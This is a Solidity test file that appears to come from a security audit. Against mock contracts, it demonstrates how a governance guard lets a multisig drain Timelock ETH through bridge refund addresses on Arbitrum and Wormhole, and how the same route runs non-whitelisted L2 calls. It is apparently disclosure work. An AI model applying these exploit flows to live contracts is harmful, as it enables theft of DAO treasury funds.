// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
import {ScoutBase} from "./ScoutBase.sol";
import {HuntTarget} from "./HuntBridgeMocks.sol";
import {TimelockController} from "@openzeppelin/contracts/governance/TimelockController.sol";
import {WormholeRelayerTimelock} from "contracts/bridges/WormholeRelayerTimelock.sol";
import {WormholeMessenger} from "contracts/bridges/WormholeMessenger.sol";

interface IArbInbox {
    function createRetryableTicket(address to, uint256 l2CallValue, uint256 maxSubmissionCost,
        address excessFeeRefundAddress, address callValueRefundAddress, uint256 gasLimit, uint256 maxFeePerGas,
        bytes calldata data) external payable returns (uint256);
}
interface IWhRelayer7 {
    function sendPayloadToEvm(uint16 targetChain, address targetAddress, bytes memory payload, uint256 receiverValue,
        uint256 gasLimit, uint16 refundChain, address refundAddress) external payable returns (uint64);
}

contract ValueFlowsTest is ScoutBase {
    address internal cmL2Wallet = address(0xC0FFEE); // an address controlled by the CM signers

    function setUp() public { setup(); }

    function _pack(address target, uint96 value, bytes memory payload) internal pure returns (bytes memory) {
        return abi.encodePacked(target, value, uint32(payload.length), payload);
    }

    /// CM schedules one call through the guarded Safe, waits, then executes it (execute is not checked by the guard).
    function _cmScheduleAndExecute(address target, uint256 value, bytes memory data, bytes32 salt) internal {
        bytes memory sched = abi.encodeCall(TimelockController.schedule, (target, value, data, bytes32(0), salt, MIN_DELAY));
        safe.execTransaction(address(timelock), 0, sched, 0);
        vm.warp(block.timestamp + MIN_DELAY + 1);
        bytes memory exec = abi.encodeCall(TimelockController.execute, (target, value, data, bytes32(0), salt));
        safe.execTransaction(address(timelock), 0, exec, 0);
    }

    // ------------------------------------------------------------------------------------------------------------
    // A-01: GuardCM never looks at the ETH value of a scheduled call nor at the refund / value arguments of the bridge
    // header. Arbitrum: the CM spends the Timelock's ETH on a retryable ticket whose refund addresses are its own.
    // ------------------------------------------------------------------------------------------------------------
    function test_A01_cmSpendsTimelockEthOnArbitrumTicketWithOwnRefundAddresses() public {
        uint256 drain = 900 ether;
        // Whitelisted L2 call (l2A[3].setValue on Arbitrum) - the only thing the guard checks
        bytes memory l2Call = abi.encodeCall(HuntTarget.setValue, (7));
        bytes memory ticket = abi.encodeCall(IArbInbox.createRetryableTicket, (address(l2A[3]), 0, 0.001 ether,
            cmL2Wallet /* excessFeeRefundAddress */, cmL2Wallet /* callValueRefundAddress */, 100_000, 1 gwei, l2Call));

        uint256 tlBefore = address(timelock).balance;
        uint256 inboxBefore = address(inbox).balance;
        _cmScheduleAndExecute(address(inbox), drain, ticket, bytes32("a01"));

        // The Timelock paid 900 ETH into the bridge. Required cost is 0.001 + 100_000 * 1 gwei = 0.0011 ETH; on Arbitrum
        // the excess (msg.value - submission cost - gas prepay - l2CallValue) is credited to excessFeeRefundAddress,
        // i.e. ~899.9989 ETH goes to the CM-chosen L2 wallet.
        assertEq(tlBefore - address(timelock).balance, drain, "timelock paid");
        assertEq(address(inbox).balance - inboxBefore, drain, "bridge received");
        (address l1Sender,,,,) = inbox.msgInfo(inbox.numMsgs() - 1);
        assertEq(l1Sender, address(timelock));
        // the refund address carried by the executed ticket is the CM's wallet (the guard never decoded it)
        assertTrue(drain - (0.001 ether + 100_000 * 1 gwei) > 899 ether);
    }

    // ------------------------------------------------------------------------------------------------------------
    // A-02: WormholeRelayerTimelock's sendPayloadToEvm has a 6-argument signature that ProcessBridgedDataWormhole does
    // not know. With WRT registered as a bridge mediator (as the DAO must, since WRT is the L2 source governor), the CM
    // can never schedule any Wormhole message, even one made only of whitelisted calls.
    // ------------------------------------------------------------------------------------------------------------
    function test_A02_cmCannotScheduleAnyWhitelistedWormholeCallViaWRT() public {
        bytes memory l2Msg = _pack(address(l2A[4]), 0, abi.encodeCall(HuntTarget.setValue, (5))); // whitelisted
        bytes memory data = abi.encodeCall(WormholeRelayerTimelock.sendPayloadToEvm,
            (WH_L2, address(whMessenger), l2Msg, 0, GAS_L2, address(timelock)));
        bytes memory sched = abi.encodeCall(TimelockController.schedule,
            (address(wrt), WH_COST, data, bytes32(0), bytes32("a02"), MIN_DELAY));
        // WrongSelector(bytes4,uint256) from ProcessBridgedDataWormhole
        vm.expectRevert(abi.encodeWithSelector(bytes4(keccak256("WrongSelector(bytes4,uint256)")),
            WormholeRelayerTimelock.sendPayloadToEvm.selector, chainOf[4]));
        safe.execTransaction(address(timelock), 0, sched, 0);

        // The old raw-relayer route passes the guard but is rejected on L2 (source governor is the WRT, not Timelock)
        bytes memory raw = abi.encodeCall(IWhRelayer7.sendPayloadToEvm,
            (WH_L2, address(whMessenger), l2Msg, 0, GAS_L2, WH_ETH, address(timelock)));
        _cmScheduleAndExecute(address(whRelayer), WH_COST, raw, bytes32("a02raw"));
        uint256 id = whRelayer.numMsgs() - 1;
        assertFalse(whRelayer.relay(id), "delivery must fail");
        assertEq(l2A[4].value(), 0, "whitelisted CM action never lands on the Wormhole L2");
    }

    /// A-02b: the only way to let the CM use WRT is to whitelist (WRT, sendPayloadToEvm) as a plain L1 call. Then
    /// nothing in the payload is checked and the refund address gets the Timelock's ETH.
    function test_A02b_whitelistingWRTGivesCmFullL2ControlAndTimelockEth() public {
        // DAO removes WRT from the mediators? Not possible (setBridgeMediatorL1BridgeParams forbids zero verifier).
        // The remaining option: whitelist WRT.sendPayloadToEvm as an L1 call. Do it with a fresh WRT not registered
        // as mediator (equivalent to the DAO deploying/using one).
        WormholeRelayerTimelock wrt2 = new WormholeRelayerTimelock(address(timelock), address(whCore),
            address(whRelayer), address(whCore), WH_ETH);
        whRelayer.setAuthorizedL1(address(wrt2), true);
        vm.prank(address(whMessenger));
        whMessenger.changeSourceGovernor(bytes32(uint256(uint160(address(wrt2)))));
        {
            address[] memory t = new address[](1); bytes4[] memory s = new bytes4[](1);
            uint256[] memory c = new uint256[](1); bool[] memory st = new bool[](1);
            t[0] = address(wrt2); s[0] = WormholeRelayerTimelock.sendPayloadToEvm.selector; c[0] = block.chainid; st[0] = true;
            vm.prank(address(timelock));
            guard.setTargetSelectorChainIds(t, s, c, st);
        }
        // CM: non-whitelisted L2 call (l2B[4].setOther) + refund of 900 ETH of Timelock funds to itself
        bytes memory l2Msg = _pack(address(l2B[4]), 0, abi.encodeCall(HuntTarget.setOther, (666)));
        bytes memory data = abi.encodeCall(WormholeRelayerTimelock.sendPayloadToEvm,
            (WH_L2, address(whMessenger), l2Msg, 0, GAS_L2, cmL2Wallet));
        uint256 tlBefore = address(timelock).balance;
        _cmScheduleAndExecute(address(wrt2), 900 ether, data, bytes32("a02b"));
        assertEq(cmL2Wallet.balance, 900 ether - WH_COST, "CM wallet got the Timelock's ETH");
        assertEq(tlBefore - address(timelock).balance, 900 ether);
        assertTrue(whRelayer.relay(whRelayer.numMsgs() - 1));
        assertEq(l2B[4].other(), 666, "non-whitelisted L2 call executed");
    }

    /// A-01b: same root cause on the raw Wormhole relayer route: receiverValue, refundChain and refundAddress are not
    /// checked. Since the L2 WormholeMessenger only accepts the WRT as source governor, a Timelock-sent raw message
    /// always fails on L2; Wormhole then refunds receiverValue (+ unused gas) to the CM-chosen refundAddress.
    function test_A01b_cmSpendsTimelockEthAsWormholeReceiverValueWithOwnRefund() public {
        uint256 rv = 500 ether;
        bytes memory l2Msg = _pack(address(l2A[4]), 0, abi.encodeCall(HuntTarget.setValue, (9))); // whitelisted
        bytes memory raw = abi.encodeCall(IWhRelayer7.sendPayloadToEvm,
            (WH_L2, address(whMessenger), l2Msg, rv, GAS_L2, WH_ETH, cmL2Wallet));
        uint256 tlBefore = address(timelock).balance;
        _cmScheduleAndExecute(address(whRelayer), WH_COST + rv, raw, bytes32("a01b"));
        assertEq(tlBefore - address(timelock).balance, WH_COST + rv, "timelock paid receiverValue");
        (address l1Sender,, uint256 v,,) = whRelayer.msgInfo(whRelayer.numMsgs() - 1);
        assertEq(l1Sender, address(timelock)); assertEq(v, rv);
        assertFalse(whRelayer.relay(whRelayer.numMsgs() - 1), "delivery fails -> receiverValue refunded to CM wallet");
    }
}
